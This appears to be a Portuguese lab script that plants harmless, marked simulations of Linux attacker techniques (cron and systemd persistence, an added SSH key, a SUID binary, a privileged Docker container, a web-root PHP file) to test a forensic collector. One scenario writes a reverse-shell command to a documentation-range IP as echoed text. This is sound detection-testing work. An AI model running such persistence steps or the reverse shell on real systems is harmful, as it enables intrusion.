#!/bin/sh
# Simula, de forma INOFENSIVA, técnicas de ataque comuns em Linux para validar
# se a coleta do pentefino-forense as revela. Todos os rastros levam o marcador
# PENTEFINO-LAB / pentefino-lab. Desfaça tudo com limpar.sh (ou reverta o snapshot).
#
# Uso (somente em VM de laboratório, como root):
#   sudo sh simular.sh --sim-estou-no-laboratorio
set -u

if [ "${1:-}" != "--sim-estou-no-laboratorio" ]; then
  echo "Este script altera o sistema. Execute apenas em VM de laboratório:"
  echo "  sudo sh $0 --sim-estou-no-laboratorio"
  exit 1
fi
if [ "$(id -u)" -ne 0 ]; then
  echo "Execute como root."; exit 1
fi

ok()   { echo "  [ok]    $*"; }
pula() { echo "  [pulou] $*"; }

echo "== Simulando cenários (marcador PENTEFINO-LAB) =="

# L1. Persistência via cron (T1053.003)
cat > /etc/cron.d/pentefino-lab <<'EOF'
# PENTEFINO-LAB: cenário L1 (cron)
*/30 * * * * root /bin/true pentefino-lab-cron
EOF
chmod 644 /etc/cron.d/pentefino-lab
ok "L1 cron em /etc/cron.d/pentefino-lab"

# L2. Persistência via serviço systemd (T1543.002)
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
  cat > /etc/systemd/system/pentefino-lab.service <<'EOF'
[Unit]
Description=PENTEFINO-LAB cenario L2 (servico persistente)

[Service]
ExecStart=/bin/sleep 86400

[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload && systemctl enable --now pentefino-lab.service >/dev/null 2>&1
  ok "L2 serviço systemd pentefino-lab.service ativo"
else
  pula "L2 systemd não está em uso nesta máquina"
fi

# L3. Chave SSH adicionada para acesso persistente (T1098.004)
mkdir -p /root/.ssh && chmod 700 /root/.ssh
[ -f /root/.ssh/authorized_keys ] && cp -p /root/.ssh/authorized_keys /root/.ssh/authorized_keys.pentefino-lab.bak
# Chave pública de exemplo, sem chave privada correspondente: não dá acesso a ninguém.
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFRSSUFHRU0tTEFCLWNoYXZlLWZhbHNhLXNlbS11c28tcmVhbA PENTEFINO-LAB-cenario-L3" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
ok "L3 chave adicionada a /root/.ssh/authorized_keys"

# L4. Processo cujo binário foi apagado do disco (T1070.004)
# Usa uma cópia de `sleep`; se ela não se mantiver de pé (ex.: coreutils multi-call,
# que depende do nome do executável), usa uma cópia do python3.
l4_iniciar() {
  cp "$(readlink -f "$1")" /dev/shm/pentefino-lab-implante && chmod 755 /dev/shm/pentefino-lab-implante
  # Uns bytes a mais no fim: o implante deixa de ter o hash do programa do
  # sistema de que foi copiado (que pode estar numa lista de hashes conhecidos).
  printf 'pentefino-lab' >> /dev/shm/pentefino-lab-implante
  shift
  nohup /dev/shm/pentefino-lab-implante "$@" >/dev/null 2>&1 &
  echo $! > /run/pentefino-lab-l4.pid
  sleep 1
  kill -0 "$(cat /run/pentefino-lab-l4.pid)" 2>/dev/null
}
if l4_iniciar "$(command -v sleep)" 86400 || \
   { command -v python3 >/dev/null 2>&1 && l4_iniciar "$(command -v python3)" -c 'import time; time.sleep(86400)'; }; then
  rm -f /dev/shm/pentefino-lab-implante
  ok "L4 processo PID $(cat /run/pentefino-lab-l4.pid) rodando a partir de binário apagado em /dev/shm"
else
  rm -f /dev/shm/pentefino-lab-implante
  pula "L4 não foi possível manter o processo em execução"
fi

# L5. Porta em escuta, como backdoor (T1571)
if command -v python3 >/dev/null 2>&1; then
  (cd /tmp && exec nohup python3 -m http.server 4444 --bind 127.0.0.1 >/dev/null 2>&1) &
  echo $! > /run/pentefino-lab-l5.pid
  ok "L5 serviço escutando em 127.0.0.1:4444 (PID $(cat /run/pentefino-lab-l5.pid))"
else
  pula "L5 python3 não encontrado"
fi

# L6. Conta local nova com privilégio (T1136.001)
if ! id labpentefino >/dev/null 2>&1; then
  useradd -m -c "PENTEFINO-LAB cenario L6" -s /bin/bash labpentefino
  for g in sudo wheel; do getent group "$g" >/dev/null && usermod -aG "$g" labpentefino; done
  passwd -l labpentefino >/dev/null 2>&1
fi
ok "L6 conta labpentefino criada (bloqueada para login) e adicionada a sudo/wheel"

# L7. Ferramenta deixada em diretório temporário oculto (T1074.001)
mkdir -p /tmp/.pentefino-lab
printf '#!/bin/sh\n# PENTEFINO-LAB cenario L7\necho inofensivo\n' > /tmp/.pentefino-lab/payload.sh
chmod 755 /tmp/.pentefino-lab/payload.sh
ok "L7 arquivo /tmp/.pentefino-lab/payload.sh"

# L8. Binário SUID plantado (T1548.001). Usa uma cópia de `id`, que é inofensiva.
cp "$(command -v id)" /var/tmp/pentefino-lab-suid
chmod 4755 /var/tmp/pentefino-lab-suid
ok "L8 binário SUID /var/tmp/pentefino-lab-suid"

# L9. Evento de autenticação suspeito nos logs (T1110)
for i in 1 2 3; do
  logger -p auth.warning -t sshd "PENTEFINO-LAB Failed password for invalid user admin from 203.0.113.50 port 5555$i ssh2"
done
ok "L9 3 eventos de falha de login registrados no log de autenticação"

# L10. Download de ferramenta pelo navegador (T1105): histórico do Firefox da conta labpentefino
aqui="$(cd "$(dirname "$0")" && pwd)"
if command -v python3 >/dev/null 2>&1 && [ -d /home/labpentefino ]; then
  perfil=/home/labpentefino/.mozilla/firefox/pentefino-lab.default
  if python3 "$aqui/../gerar_historico.py" --firefox "$perfil/places.sqlite" --wal \
       --destino /home/labpentefino/Downloads/ferramenta-lab.sh >/dev/null; then
    chown -R labpentefino: /home/labpentefino/.mozilla 2>/dev/null
    ok "L10 histórico do Firefox com download de ferramenta-lab.sh em $perfil"
  else
    pula "L10 não foi possível criar o histórico (python3 sem o módulo sqlite3?)"
  fi
else
  pula "L10 python3 ou a conta labpentefino não estão disponíveis"
fi

# L11. Contêiner privilegiado com a raiz da máquina montada (T1611). O contêiner é só criado,
# a partir de uma imagem vazia feita na hora: nada é baixado nem executado.
if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then
  docker rm -f pentefino-lab >/dev/null 2>&1
  if tar -c -f - -T /dev/null | docker import - pentefino-lab:vazia >/dev/null 2>&1 &&
     docker create --name pentefino-lab --privileged -v /:/hospedeiro pentefino-lab:vazia /pentefino-lab >/dev/null 2>&1; then
    ok "L11 contêiner pentefino-lab criado em modo privilegiado com / montada"
  else
    pula "L11 não foi possível criar o contêiner"
  fi
else
  pula "L11 Docker não está disponível"
fi

# L12. Comando suspeito registrado pelo auditd (T1027): regra de auditoria para execve e um
# comando inofensivo que decodifica Base64.
if command -v auditctl >/dev/null 2>&1 && auditctl -a always,exit -F arch=b64 -S execve -k pentefino-lab >/dev/null 2>&1; then
  sh -c 'echo VFJJQUdFTS1MQUI= | base64 -d >/dev/null'
  sleep 1
  auditctl -d always,exit -F arch=b64 -S execve -k pentefino-lab >/dev/null 2>&1
  ok "L12 auditd registrou 'base64 -d' com a chave pentefino-lab"
else
  pula "L12 auditd não está disponível (instale o pacote auditd para este cenário)"
fi

# L13. Script deixado na pasta do site (T1505.003). O arquivo só imprime um texto.
if [ ! -d /var/www/html ]; then
  mkdir -p /var/www/html && : > /var/www/html/.pentefino-lab-criada
fi
printf '<?php /* PENTEFINO-LAB cenario L13 */ echo "inofensivo"; ?>\n' > /var/www/html/pentefino-lab.php
ok "L13 script /var/www/html/pentefino-lab.php"

# L14. Cron que chama um script de nome inocente e um arquivo de pasta temporária (T1053.003).
# A linha do agendamento não tem nada de suspeito; o conteúdo do script, sim. O horário é
# 30 de fevereiro, que não existe: o cron nunca executa. O script só imprime um texto.
cat > /usr/local/bin/pentefino-lab-atualiza.sh <<'EOF'
#!/bin/sh
# PENTEFINO-LAB cenario L14: a linha abaixo so imprime o texto de um shell reverso.
echo "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1" > /dev/null
EOF
chmod 755 /usr/local/bin/pentefino-lab-atualiza.sh
cat > /etc/cron.d/pentefino-lab-script <<'EOF'
# PENTEFINO-LAB: cenário L14 (cron que chama script)
0 0 30 2 * root /usr/local/bin/pentefino-lab-atualiza.sh >/dev/null 2>&1
0 0 30 2 * root sh /tmp/.pentefino-lab/payload.sh
EOF
chmod 644 /etc/cron.d/pentefino-lab-script
ok "L14 cron /etc/cron.d/pentefino-lab-script chama /usr/local/bin/pentefino-lab-atualiza.sh"

echo
echo "Pronto. Agora rode a coleta (perfil completo) e depois: python3 lab/conferir.py <coleta.zip>"
